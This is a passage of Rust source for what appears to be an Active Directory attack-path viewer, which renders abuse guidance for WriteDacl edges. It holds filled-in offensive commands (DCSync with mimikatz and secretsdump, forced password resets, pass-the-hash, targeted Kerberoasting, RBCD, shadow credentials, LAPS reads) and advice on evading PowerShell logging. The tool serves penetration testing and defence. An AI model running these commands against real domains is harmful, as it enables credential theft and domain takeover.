                &format!("Add-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights DCSync"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Once you have granted yourself this permission, you may use the mimikatz dcsync function to retrieve the password material of arbitrary principals on the domain:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("lsadump::dcsync /domain:{target_name} /user:Administrator"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Cleanup can be done using the Remove-DomainObjectAcl function:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Remove-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights DCSync"),
                width,
            );
        }
        NodeKind::GPO => {
            ui_push_right_paragraph(
                &mut lines,
                "To abuse WriteDacl to a GPO object, you may grant yourself the GenericAll permission.",
                width,
            );
            ui_push_write_dacl_credentials(&mut lines, source_name, source_kind, width);
            ui_push_right_code(
                &mut lines,
                &format!("Add-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights All"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "With full control of a GPO, you may modify it and push a policy to affected users and computers, for example an immediate scheduled task with item-level targeting. The group policy client may take at least two hours to apply the policy.",
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Cleanup can be done using the Remove-DomainObjectAcl function:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("Remove-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights All"),
                width,
            );
        }
        NodeKind::OU => {
            ui_push_right_section(&mut lines, "Control of the Organizational Unit");
            ui_push_right_paragraph(
                &mut lines,
                "With WriteDACL access on the OU object, you may grant yourself GenericAll against the OU, then set another ACE on the OU that inherits to its descendent objects. This can be accomplished using Add-DomainObjectAcl in PowerView.",
                width,
            );
            ui_push_write_dacl_credentials(&mut lines, source_name, source_kind, width);
            ui_push_right_code(
                &mut lines,
                &format!("Add-DomainObjectAcl -Credential $Cred -TargetIdentity '{target_identity}' -Rights All"),
                width,
            );
            ui_push_right_section(&mut lines, "Generic Descendent Object Takeover");
            ui_push_right_paragraph(
                &mut lines,
                format!("Apply a GenericAll ACE on {target_name} that inherits to all object types. Objects with ACL inheritance disabled, including AdminSDHolder-protected objects, are not affected."),
                width,
            );
        }
        NodeKind::Container => {
            ui_push_right_paragraph(
                &mut lines,
                "With WriteDacl on the container object, you may grant yourself the GenericAll permission inherited to child objects.",
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Use a DirectoryServices.ActiveDirectoryAccessRule with GenericAll rights and Descendents inheritance, add it to the container's ObjectSecurity ACL, and commit the changes.",
                width,
            );
        }
        NodeKind::CertTemplate => ui_push_right_paragraph(
            &mut lines,
            "With WriteDacl permission over a certificate template, you can grant yourself GenericAll. With GenericAll, you may be able to perform an ESC4 attack by modifying the template's attributes. BloodHound will in that case create an ADCSESC4 edge from the principal to the forest domain node.",
            width,
        ),
        NodeKind::EnterpriseCA => ui_push_right_paragraph(
            &mut lines,
            "With WriteDacl permission over an enterprise CA, you can grant yourself GenericAll. With GenericAll, you can publish certificate templates to the enterprise CA by adding the CN name of the template in the enterprise CA object's certificateTemplates attribute. This action may enable you to perform an ADCS domain escalation.",
            width,
        ),
        NodeKind::RootCA => ui_push_right_paragraph(
            &mut lines,
            "With WriteDacl permission over a root CA, you can grant yourself GenericAll. With GenericAll, you can make a rogue certificate trusted as a root CA in the AD forest by adding the certificate in the root CA object's cACertificate attribute. This action may enable you to perform an ADCS domain escalation.",
            width,
        ),
        NodeKind::NTAuthStore => ui_push_right_paragraph(
            &mut lines,
            "With WriteDacl permission over a NTAuth store, you can grant yourself GenericAll. With GenericAll, you can make an enterprise CA certificate trusted for NT (domain) authentication in the AD forest by adding the certificate in the root CA object's cACertificate attribute. This action may enable you to perform an ADCS domain escalation.",
            width,
        ),
        _ => ui_push_right_paragraph(
            &mut lines,
            "No abuse information available for this node type.",
            width,
        ),
    }

    lines
}

fn ui_write_dacl_linux_abuse_lines(
    graph: &Graph,
    edge: &abh_schema::EdgeRecord,
    width: usize,
) -> Vec<String> {
    let source_name = graph.node_name(edge.src);
    let target_name = graph.node_name(edge.dst);
    let source_account = ui_abuse_short_name(graph, edge.src);
    let target_account = ui_abuse_short_name(graph, edge.dst);
    let source_identity = ui_powershell_single_quote(source_name);
    let target_identity = ui_powershell_single_quote(target_name);
    let target = graph.node(edge.dst);
    let target_kind = target.map(|node| node.kind).unwrap_or(NodeKind::Unknown);
    let target_dn = target
        .and_then(|node| node.distinguished_name)
        .map(|id| graph.str(id))
        .unwrap_or(target_name);
    let target_dn = ui_powershell_single_quote(target_dn);
    let mut lines = Vec::new();

    match target_kind {
        NodeKind::Group => {
            ui_push_right_section(&mut lines, "Modifying the rights");
            ui_push_right_paragraph(
                &mut lines,
                "To abuse WriteDacl to a group object, you may grant yourself the AddMember permission.",
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Impacket's dacledit can be used for that purpose (see the grant rights reference).",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("dacledit.py -action 'write' -rights 'WriteMembers' -principal '{source_account}' -target-dn '{target_dn}' 'domain'/'controlledUser':'password'"),
                width,
            );

            ui_push_right_section(&mut lines, "Adding to the group");
            ui_push_right_paragraph(&mut lines, "You can now add members to the group.", width);
            ui_push_right_paragraph(
                &mut lines,
                "Use samba's net tool to add the user to the target group. Credentials can be supplied in cleartext or prompted interactively if omitted:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("net rpc group addmem \"{target_account}\" \"TargetUser\" -U \"DOMAIN\"/\"ControlledUser\"%\"Password\" -S \"DomainController\""),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "It can also be done with pass-the-hash using pth-toolkit's net tool. If the LM hash is not known, use ffffffffffffffffffffffffffffffff.",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("pth-net rpc group addmem \"{target_account}\" \"TargetUser\" -U \"DOMAIN\"/\"ControlledUser\"%\"LMhash\":\"NThash\" -S \"DomainController\""),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Finally, verify that the user was successfully added to the group:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("net rpc group members \"{target_account}\" -U \"DOMAIN\"/\"ControlledUser\"%\"Password\" -S \"DomainController\""),
                width,
            );

            ui_push_right_section(&mut lines, "Cleanup");
            ui_push_right_code(
                &mut lines,
                &format!("dacledit.py -action 'remove' -rights 'WriteMembers' -principal '{source_account}' -target-dn '{target_dn}' 'domain'/'controlledUser':'password'"),
                width,
            );
        }
        NodeKind::User => {
            ui_push_linux_full_control(
                &mut lines,
                source_account.as_str(),
                target_account.as_str(),
                width,
            );

            ui_push_right_section(&mut lines, "Targeted Kerberoast");
            ui_push_right_paragraph(
                &mut lines,
                "A targeted kerberoast attack can be performed using targetedKerberoast.py:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("targetedKerberoast.py -v -d 'domain.local' -u 'controlledUser' -p 'ItsPassword' --request-user '{target_identity}'"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "The tool attempts the targeted Kerberoast attack, obtains a crackable hash, and performs cleanup automatically. The recovered hash can be cracked offline.",
                width,
            );

            ui_push_right_section(&mut lines, "Force Change Password");
            ui_push_right_paragraph(
                &mut lines,
                "Use samba's net tool to change the user's password. Credentials and the new password can be supplied in cleartext or prompted interactively if omitted.",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("net rpc password \"{target_account}\" \"newP@ssword2022\" -U \"DOMAIN\"/\"ControlledUser\"%\"Password\" -S \"DomainController\""),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "It can also be done with pass-the-hash using pth-toolkit's net tool. If the LM hash is not known, use ffffffffffffffffffffffffffffffff.",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("pth-net rpc password \"{target_account}\" \"newP@ssword2022\" -U \"DOMAIN\"/\"ControlledUser\"%\"LMhash\":\"NThash\" -S \"DomainController\""),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "With the target user's plaintext password, you can start an agent as that user, use the credentials with ACL abuse functions, or access systems available to that user.",
                width,
            );

            ui_push_linux_shadow_credentials(&mut lines, target_name, width);
        }
        NodeKind::Computer => {
            ui_push_linux_full_control(
                &mut lines,
                source_account.as_str(),
                target_account.as_str(),
                width,
            );
            if target.is_some_and(|node| node.flags.contains(NodeFlags::LAPS)) {
                ui_push_right_section(&mut lines, "Retrieve LAPS Password");
                ui_push_right_paragraph(
                    &mut lines,
                    format!("The GenericAll permission allows {source_name} to retrieve the LAPS (RID 500 administrator) password for {target_name}."),
                    width,
                );
                ui_push_right_paragraph(
                    &mut lines,
                    "Legacy LAPS uses ms-Mcs-AdmPwd and ms-Mcs-AdmPwdExpirationTime. Windows LAPS uses msLAPS-Password, msLAPS-PasswordExpirationTime, msLAPS-EncryptedPassword, msLAPS-EncryptedPasswordHistory, msLAPS-EncryptedDSRMPassword, and msLAPS-EncryptedDSRMPasswordHistory.",
                    width,
                );
                ui_push_right_paragraph(
                    &mut lines,
                    "Plaintext attributes can be read with an LDAP client such as bloodyAD:",
                    width,
                );
                ui_push_right_code(
                    &mut lines,
                    "bloodyAD --host $DC_IP -d $DOMAIN -u $USER -p $PASSWORD get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime",
                    width,
                );
                ui_push_right_paragraph(
                    &mut lines,
                    "See Windows Abuse for retrieving and decrypting encrypted attributes.",
                    width,
                );
            }
            ui_push_linux_rbcd(&mut lines, target_name, width);
            ui_push_linux_shadow_credentials(&mut lines, target_name, width);
        }
        NodeKind::Domain => {
            ui_push_right_paragraph(
                &mut lines,
                "To abuse WriteDacl to a domain object, you may grant yourself the DCSync permissions. Impacket's dacledit can be used for that purpose:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("dacledit.py -action 'write' -rights 'DCSync' -principal '{source_identity}' -target-dn '{target_dn}' 'domain'/'controlledUser':'password'"),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "Cleanup of the added ACL can be performed later with the same tool:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("dacledit.py -action 'remove' -rights 'DCSync' -principal '{source_identity}' -target-dn '{target_dn}' 'domain'/'controlledUser':'password'"),
                width,
            );

            ui_push_right_section(&mut lines, "DCSync");
            ui_push_right_paragraph(
                &mut lines,
                format!("The replication permissions allow {source_name} to replicate objects from the domain {target_name}. This can be abused using Impacket's secretsdump.py:"),
                width,
            );
            ui_push_right_code(
                &mut lines,
                "secretsdump 'DOMAIN'/'USER':'PASSWORD'@'DOMAINCONTROLLER'",
                width,
            );

            ui_push_right_section(&mut lines, "Generic Descendent Object Takeover");
            ui_push_right_paragraph(
                &mut lines,
                "Apply an inheritable GenericAll ACE on the domain to obtain control of descendant objects using Impacket's dacledit:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("dacledit.py -action 'write' -rights 'FullControl' -inheritance -principal '{source_identity}' -target-dn '{target_dn}' 'domain'/'user':'password'"),
                width,
            );
            ui_push_linux_inheritance_warning(&mut lines, "domain", width);
        }
        NodeKind::GPO => {
            ui_push_linux_full_control(
                &mut lines,
                source_identity.as_str(),
                target_identity.as_str(),
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "With full control of a GPO, you may modify it and affect its users and computers, for example by adding an immediate scheduled task with item-level targeting. The group policy client may take at least two hours to apply the policy.",
                width,
            );
            ui_push_right_paragraph(
                &mut lines,
                "pyGPOAbuse.py can be used for that purpose.",
                width,
            );
        }
        NodeKind::OU => {
            ui_push_right_section(&mut lines, "Control of the Organization Unit");
            ui_push_right_paragraph(
                &mut lines,
                "With WriteDacl to an OU object, you may grant yourself the GenericAll permission.",
                width,
            );
            ui_push_right_section(&mut lines, "Generic Descendent Object Takeover");
            ui_push_right_paragraph(
                &mut lines,
                "Apply a GenericAll ACE on the OU that inherits to all object types using Impacket's dacledit:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("dacledit.py -action 'write' -rights 'FullControl' -inheritance -principal '{source_identity}' -target-dn '{target_dn}' 'domain'/'user':'password'"),
                width,
            );
            ui_push_right_section(&mut lines, "Targeted Descendent Object Takeover");
            ui_push_right_paragraph(
                &mut lines,
                "For a more targeted approach, specify the precise right and descendant object types. Refer to Windows Abuse for an example.",
                width,
            );
            ui_push_linux_inheritance_warning(&mut lines, "OU", width);
        }
        NodeKind::Container => {
            ui_push_right_section(&mut lines, "Control of the Container");
            ui_push_right_paragraph(
                &mut lines,
                "With WriteDacl to a container object, you may grant yourself the GenericAll permission.",
                width,
            );
            ui_push_right_section(&mut lines, "Generic Descendent Object Takeover");
            ui_push_right_paragraph(
                &mut lines,
                "Apply an inheritable GenericAll ACE on the container using Impacket's dacledit:",
                width,
            );
            ui_push_right_code(
                &mut lines,
                &format!("dacledit.py -action 'write' -rights 'FullControl' -inheritance -principal '{source_identity}' -target-dn '{target_dn}' 'domain'/'user':'password'"),
                width,
            );
            ui_push_right_section(&mut lines, "Targeted Descendent Object Takeover");
            ui_push_right_paragraph(
                &mut lines,
                "For a more targeted approach, specify the precise right and descendant object types. Refer to Windows Abuse for an example.",
                width,
            );
        }
        NodeKind::CertTemplate => ui_push_right_paragraph(
            &mut lines,
            "With WriteDacl permission over a certificate template, you can grant yourself GenericAll. With GenericAll, you may be able to perform an ESC4 attack by modifying the template's attributes. BloodHound will in that case create an ADCSESC4 edge from the principal to the forest domain node.",
            width,
        ),
        NodeKind::EnterpriseCA => ui_push_right_paragraph(
            &mut lines,
            "With WriteDacl permission over an enterprise CA, you can grant yourself GenericAll. With GenericAll, you can publish certificate templates by adding the template CN to the enterprise CA object's certificateTemplates attribute. This may enable an ADCS domain escalation.",
            width,
        ),
        NodeKind::RootCA => ui_push_right_paragraph(
            &mut lines,
            "With WriteDacl permission over a root CA, you can grant yourself GenericAll. With GenericAll, you can make a rogue certificate trusted as a root CA in the AD forest by adding it to the root CA object's cACertificate attribute. This may enable an ADCS domain escalation.",
            width,
        ),
        NodeKind::NTAuthStore => ui_push_right_paragraph(
            &mut lines,
            "With WriteDacl permission over a NTAuth store, you can grant yourself GenericAll. With GenericAll, you can make an enterprise CA certificate trusted for NT authentication by adding it to the cACertificate attribute. This may enable an ADCS domain escalation.",
            width,
        ),
        _ => ui_push_right_paragraph(
            &mut lines,
            "No abuse information available for this node type.",
            width,
        ),
    }

    lines
}

fn ui_push_linux_full_control(
    lines: &mut Vec<String>,
    source_account: &str,
    target_account: &str,
    width: usize,
) {
    ui_push_right_paragraph(
        lines,
        "To abuse WriteDacl to this object, you may grant yourself the GenericAll permission. Impacket's dacledit can be used for that purpose:",
        width,
    );
    ui_push_right_code(
        lines,
        &format!("dacledit.py -action 'write' -rights 'FullControl' -principal '{source_account}' -target '{target_account}' 'domain'/'controlledUser':'password'"),
        width,
    );
    ui_push_right_paragraph(
        lines,
        "Cleanup of the added ACL can be performed later with the same tool:",
        width,
    );
    ui_push_right_code(
        lines,
        &format!("dacledit.py -action 'remove' -rights 'FullControl' -principal '{source_account}' -target '{target_account}' 'domain'/'controlledUser':'password'"),
        width,
    );
}

fn ui_push_linux_rbcd(lines: &mut Vec<String>, target_name: &str, width: usize) {
    ui_push_right_section(lines, "Resource-Based Constrained Delegation");
    ui_push_right_paragraph(
        lines,
        "If you do not control an account with an SPN, add an attacker-controlled computer with Impacket's addcomputer.py:",
        width,
    );
    ui_push_right_code(
        lines,
        "addcomputer.py -method LDAPS -computer-name 'ATTACKERSYSTEM$' -computer-pass 'Summer2018!' -dc-host $DomainController -domain-netbios $DOMAIN 'domain/user:password'",
        width,
    );
    ui_push_right_paragraph(
        lines,
        "Configure the target so the attacker-controlled computer can delegate to it using rbcd.py:",
        width,
    );
    ui_push_right_code(
        lines,
        &format!("rbcd.py -delegate-from 'ATTACKERSYSTEM$' -delegate-to '{target_name}' -action 'write' 'domain/user:password'"),
        width,
    );
    ui_push_right_paragraph(
        lines,
        "Obtain a service ticket for the service you want to access as the impersonated administrator using getST.py:",
        width,
    );
    ui_push_right_code(
        lines,
        &format!("getST.py -spn 'cifs/{target_name}' -impersonate 'admin' 'domain/attackersystem$:Summer2018!'"),
        width,
    );
    ui_push_right_paragraph(
        lines,
        "The ticket can then be used with Pass-the-Ticket and may grant access to the target computer.",
        width,
    );
}

fn ui_push_linux_shadow_credentials(lines: &mut Vec<String>, target_name: &str, width: usize) {
    ui_push_right_section(lines, "Shadow Credentials attack");
    ui_push_right_paragraph(lines, "To abuse this permission, use pyWhisker:", width);
    ui_push_right_code(
        lines,
        &format!("pywhisker.py -d \"domain.local\" -u \"controlledAccount\" -p \"somepassword\" --target \"{target_name}\" --action \"add\""),
        width,
    );
    ui_push_right_paragraph(
        lines,
        "For other optional parameters, view the pyWhisker documentation.",
        width,
    );
}

fn ui_push_linux_inheritance_warning(lines: &mut Vec<String>, target: &str, width: usize) {
    ui_push_right_section(lines, "Objects for which ACL inheritance is disabled");
    ui_push_right_paragraph(
        lines,
        "The inherited ACE will not affect objects with ACL inheritance disabled, such as AdminSDHolder-protected objects with adminCount=1, including objects in nested OUs.",
        width,
    );
    ui_push_right_paragraph(
        lines,
        format!("GenericAll over the {target} may instead permit gPLink modification, allowing a malicious GPO to execute commands on child users and computers through an immediate scheduled task. This requires appropriate DNS or machine-account capabilities and non-trivial setup."),
        width,
    );
    ui_push_right_paragraph(
        lines,
        "From Linux, this gPLink attack can be performed with OUned.py. Be mindful that every affected user and computer will attempt to fetch and apply the malicious GPO.",
        width,
    );
}

fn ui_write_dacl_opsec_lines(width: usize) -> Vec<String> {
    let mut lines = Vec::new();
    ui_push_right_paragraph(
        &mut lines,
        "When using the PowerView functions, keep in mind that PowerShell v5 introduced several security mechanisms that make it much easier for defenders to see what's going on with PowerShell in their network, such as script block logging and AMSI. You can bypass those security mechanisms by downgrading to PowerShell v2, which all PowerView functions support.",
        width,
    );
    ui_push_right_paragraph(
        &mut lines,
        "Modifying permissions on an object will generate 4670 and 4662 events on the domain controller that handled the request.",
        width,
    );
    ui_push_right_paragraph(
        &mut lines,
        "Additional opsec considerations depend on the target object and how to take advantage of this permission. Opsec considerations for each abuse primitive are documented on the specific abuse edges and on the BloodHound wiki.",
        width,
    );
    lines
}

fn ui_write_dacl_reference_lines(_width: usize) -> Vec<String> {
    const REFERENCES: [&str; 28] = [
        "https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1",
        "https://www.youtube.com/watch?v=z8thoG7gPd0",
        "https://eladshamir.com/2019/01/28/Wagging-the-Dog.html",
        "https://github.com/GhostPack/Rubeus#s4u",
        "https://github.com/n00py/DCSync",
        "https://gist.github.com/HarmJ0y/224dbfef83febdaf885a8451e40d52ff",
        "https://blog.harmj0y.net/redteaming/another-word-on-delegation/",
        "https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1",
        "https://github.com/Kevin-Robertson/Powermad#new-machineaccount",
        "https://docs.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectorysecurityinheritance?view=netframework-4.8",
        "https://github.com/Kevin-Robertson/Powermad#new-machineaccount",
        "https://www.thehacker.recipes/ad/movement/dacl/addmember",
        "https://www.thehacker.recipes/ad/movement/dacl/targeted-kerberoasting",
        "https://www.thehacker.recipes/ad/movement/group-policies",
        "https://www.thehacker.recipes/ad/movement/dacl/forcechangepassword",
        "https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials",
        "https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync",
        "https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd",
        "https://www.thehacker.recipes/ad/movement/dacl/grant-rights",
        "https://github.com/eladshamir/Whisker",
        "https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab",
        "https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf",
        "https://decoder.cloud/2023/11/20/a-deep-dive-in-cert-publishers-group/",
        "https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53",
        "https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9",
        "https://learn.microsoft.com/en-us/powershell/module/laps/get-lapsadpassword",
        "https://github.com/xpn/RandomTSScripts/tree/master/lapsv2decrypt",
        "https://github.com/CravateRouge/bloodyAD",
    ];
    let mut lines = Vec::new();
    for reference in REFERENCES {
        lines.push(reference.to_owned());
    }
    lines
}

fn ui_push_write_dacl_credentials(
    lines: &mut Vec<String>,
    source_name: &str,
    source_kind: NodeKind,
    width: usize,
) {
    let actor = if source_kind == NodeKind::User {
        format!("{source_name} if you are not running a process as that user")
    } else {
        format!("a member of {source_name} if you are not running a process as a member")
    };
    ui_push_right_paragraph(
        lines,
        format!("You may need to authenticate to the Domain Controller as {actor}. To do this in conjunction with Add-DomainObjectAcl, first create a PSCredential object:"),
        width,
    );
    ui_push_right_code(
        lines,
        "$SecPassword = ConvertTo-SecureString 'Password123!' -AsPlainText -Force\n$Cred = New-Object System.Management.Automation.PSCredential('TESTLAB\\dfm.a', $SecPassword)",
        width,
    );
}

fn ui_push_right_section(lines: &mut Vec<String>, title: &str) {
    if lines.last().is_some_and(|line| !line.is_empty()) {
        lines.push(String::new());
    }
    lines.push(title.to_owned());
}

fn ui_push_right_paragraph(lines: &mut Vec<String>, text: impl AsRef<str>, width: usize) {
    for paragraph in text.as_ref().lines() {
        lines.extend(ui_wrap_prefixed_line("", paragraph, width, usize::MAX));
    }
    lines.push(String::new());
}

fn ui_push_right_code(lines: &mut Vec<String>, code: &str, _width: usize) {
    for line in code.lines() {
        lines.push(format!("  {line}"));
    }
    lines.push(String::new());
}

fn ui_powershell_single_quote(value: &str) -> String {
    value.replace('\'', "''")
}

#[cfg(test)]
fn ui_right_node_detail_lines(graph: &Graph, id: NodeId) -> Result<Vec<String>> {
    Ok(ui_right_node_detail_rows(graph, id)?
        .into_iter()
        .map(|line| line.text)
        .collect())
}

fn ui_right_node_detail_rows(graph: &Graph, id: NodeId) -> Result<Vec<UiPanelLine>> {
    let node = graph.node(id).context("node not found")?;
    let mut lines = Vec::new();
    let mut seen = BTreeSet::new();

    ui_push_detail_section(
        &mut lines,
        "Identity",
        ui_identity_detail_rows(graph, id, node, &mut seen),
    );

    for section in ui_detail_sections_for_kind(node.kind) {
        ui_push_detail_section(
            &mut lines,
            section.title,
            ui_detail_section_rows(graph, id, node, &section, &mut seen),
        );
    }

    ui_push_detail_section(
        &mut lines,
        "Collection",
        ui_detail_section_rows(
            graph,
            id,
            node,
            &UiDetailSection {
                title: "Collection",
                fields: vec![
                    UiDetailField::new("Source File", &["source_file", "source"]),
                    UiDetailField::new("Schema Version", &["schema_version"]),
                    UiDetailField::new(
                        "Last Collected",
                        &["lastcollected", "lastcollectedbybloodhound"],
                    ),
                    UiDetailField::new(
                        "Last Seen by BloodHound",
                        &["lastseen", "lastseenbybloodhound"],
                    ),
                ],
            },
            &mut seen,
        ),
    );

    let other = ui_other_property_rows(graph, id, &seen);
    ui_push_detail_section(&mut lines, "Other Properties", other);
    Ok(lines)
}

#[derive(Debug, Clone, Copy)]
struct UiDetailField {
    label: &'static str,
    aliases: &'static [&'static str],
}

impl UiDetailField {
    const fn new(label: &'static str, aliases: &'static [&'static str]) -> Self {
        Self { label, aliases }
    }
}

#[derive(Debug, Clone)]
struct UiDetailSection {
    title: &'static str,
    fields: Vec<UiDetailField>,
}

fn ui_right_filter_line(
    text: impl Into<String>,
    kind: NodeKind,
    key: &str,
    value: QueryLiteral,
) -> UiPanelLine {
    UiPanelLine::clickable(
        text,
        UiClickAction::InsertQueryFilter(UiQueryFilter {
            kind,
            key: key.to_owned(),
            value,
        }),
    )
}

fn ui_identity_detail_rows(
    graph: &Graph,
    id: NodeId,
    node: &abh_schema::NodeRecord,
    seen: &mut BTreeSet<String>,
) -> Vec<UiPanelLine> {
    let row = |text: String, key: &str, value: QueryLiteral| {
        ui_right_filter_line(text, node.kind, key, value)
    };
    let mut rows = vec![
        row(
            format!("Internal ID: {id}"),
            "id",
            QueryLiteral::Number(id.to_string()),
        ),
        row(
            format!("Node Type: {}", node.kind),
            "kind",
            QueryLiteral::String(node.kind.as_str().to_owned()),
        ),
        row(
            format!("Name: {}", graph.str(node.primary_name)),
            "name",
            QueryLiteral::String(graph.str(node.primary_name).to_owned()),
        ),
    ];
    ui_mark_seen_aliases(
        seen,
        &[
            "id",
            "kind",
            "type",
            "label",
            "name",
            "displayname",
            "samaccountname",
            "userprincipalname",
        ],
    );
    if let Some(object_id) = node.object_id {
        rows.push(row(
            format!("Object ID: {}", graph.str(object_id)),
            "objectid",
            QueryLiteral::String(graph.str(object_id).to_owned()),
        ));
        ui_mark_seen_aliases(
            seen,
            &[
                "objectid",
                "object_id",
                "objectidentifier",
                "objectguid",
                "id",
            ],
        );
    }
    if let Some(sid) = node.sid {
        rows.push(row(
            format!("SID: {}", graph.str(sid)),
            "sid",
            QueryLiteral::String(graph.str(sid).to_owned()),
        ));
        ui_mark_seen_aliases(seen, &["sid", "objectsid"]);
        if let Some(domain_sid) = ui_domain_sid_from_sid(graph.str(sid)) {
            rows.push(UiPanelLine::text(format!("Domain SID: {domain_sid}")));
        }
    }
    if let Some(dn) = node.distinguished_name {
        rows.push(row(
            format!("Distinguished Name: {}", graph.str(dn)),
            "distinguishedname",
            QueryLiteral::String(graph.str(dn).to_owned()),
        ));
        ui_mark_seen_aliases(seen, &["distinguishedname", "distinguished_name", "dn"]);
    }
    if let Some(domain) = ui_node_domain(graph, id) {
        rows.push(UiPanelLine::text(format!("Domain FQDN: {domain}")));
        ui_mark_seen_aliases(seen, &["domain", "domainfqdn"]);
    }
    let tier_zero = ui_node_has_effective_bitmap(graph, id, "tier_zero");
    rows.push(row(
        format!("Tier Zero: {tier_zero}"),
        "tierzero",
        QueryLiteral::Bool(tier_zero),
    ));
    let high_value = ui_node_has_effective_bitmap(graph, id, "high_value") || tier_zero;
    rows.push(row(
        format!("High Value: {high_value}"),
        "highvalue",
        QueryLiteral::Bool(high_value),
    ));
    let owned = node.flags.contains(NodeFlags::OWNED);
    rows.push(row(
        format!("Owned: {owned}"),
        "owned",
        QueryLiteral::Bool(owned),
    ));
    ui_mark_seen_aliases(seen, &["tierzero", "tier_zero", "highvalue", "owned"]);
    rows
}

fn ui_detail_sections_for_kind(kind: NodeKind) -> Vec<UiDetailSection> {
    let mut sections = Vec::new();
    match kind {
        NodeKind::Domain => sections.extend([
            UiDetailSection {
                title: "Domain Policy",
                fields: vec![
                    UiDetailField::new(
                        "Functional Level",
                        &["functionallevel", "domainfunctionallevel"],
                    ),
                    UiDetailField::new(
                        "Machine Account Quota",
                        &[
                            "machineaccountquota",
                            "ms-ds-machineaccountquota",
                            "msdsmachineaccountquota",
                        ],
                    ),
                    UiDetailField::new(
                        "Minimum Password Length",
                        &["minpwdlength", "minpasswordlength"],
                    ),
                    UiDetailField::new("Minimum Password Age", &["minpwdage", "minpasswordage"]),
                    UiDetailField::new("Maximum Password Age", &["maxpwdage", "maxpasswordage"]),
                    UiDetailField::new(
                        "Password History Length",
                        &["pwdhistorylength", "passwordhistorylength"],
                    ),
                    UiDetailField::new(
                        "Password Properties",
                        &["pwdproperties", "passwordproperties"],
                    ),
                    UiDetailField::new("Lockout Threshold", &["lockoutthreshold"]),
                    UiDetailField::new("Lockout Duration", &["lockoutduration"]),
                    UiDetailField::new(
                        "Lockout Observation Window",
                        &["lockoutobservationwindow", "lockoutwindow"],
                    ),
                    UiDetailField::new("Force Logoff", &["forcelogoff", "forceLogoff"]),
                    UiDetailField::new(
                        "Expire Passwords on Smart Card Only Accounts",
                        &["expirepasswordsonsmartcardonlyaccounts"],
                    ),
                ],
            },
            UiDetailSection {
                title: "Directory",
                fields: vec![
                    UiDetailField::new("Description", &["description"]),
                    UiDetailField::new("Created", &["whencreated", "created"]),
                    UiDetailField::new(
                        "ACL Inheritance Denied",
                        &["isaclprotected", "aclinheritancedenied"],
                    ),
                    UiDetailField::new("Deleted", &["isdeleted", "deleted"]),
                ],
            },
        ]),
        NodeKind::User => sections.extend([
            UiDetailSection {
                title: "Account",
                fields: vec![
                    UiDetailField::new("Display Name", &["displayname"]),
                    UiDetailField::new("SAM Account Name", &["samaccountname"]),
                    UiDetailField::new("Email", &["email", "mail"]),
                    UiDetailField::new("Title", &["title"]),
                    UiDetailField::new("Description", &["description"]),
                    UiDetailField::new("Enabled", &["enabled"]),
                    UiDetailField::new("Locked Out", &["lockedout", "locked"]),
                    UiDetailField::new("Admin Count", &["admincount"]),
                    UiDetailField::new(
                        "AdminSDHolder Protected",
                        &["adminsdholderprotected", "adminsdholder"],
                    ),
                    UiDetailField::new(
                        "ACL Inheritance Denied",
                        &["isaclprotected", "aclinheritancedenied"],
                    ),
                    UiDetailField::new("Created", &["whencreated", "created"]),
                ],
            },
            UiDetailSection {
                title: "Password and Kerberos",
                fields: vec![
                    UiDetailField::new("Password Last Set", &["pwdlastset", "passwordlastset"]),
                    UiDetailField::new(
                        "Password Never Expires",
                        &["pwdneverexpires", "passwordneverexpires"],
                    ),
                    UiDetailField::new(
                        "Password Not Required",
                        &["passwordnotreqd", "passwordnotrequired"],
                    ),
                    UiDetailField::new(
                        "Do Not Require Pre-Authentication",
                        &["dontreqpreauth", "asreproastable"],
                    ),
                    UiDetailField::new("Has SPN", &["hasspn", "kerberoastable"]),
                    UiDetailField::new(
                        "Service Principal Names",
                        &["serviceprincipalnames", "spn", "spns"],
                    ),
                    UiDetailField::new("Sensitive", &["sensitive", "markedsensitive"]),
                    UiDetailField::new("Trusted To Auth", &["trustedtoauth"]),
                    UiDetailField::new(
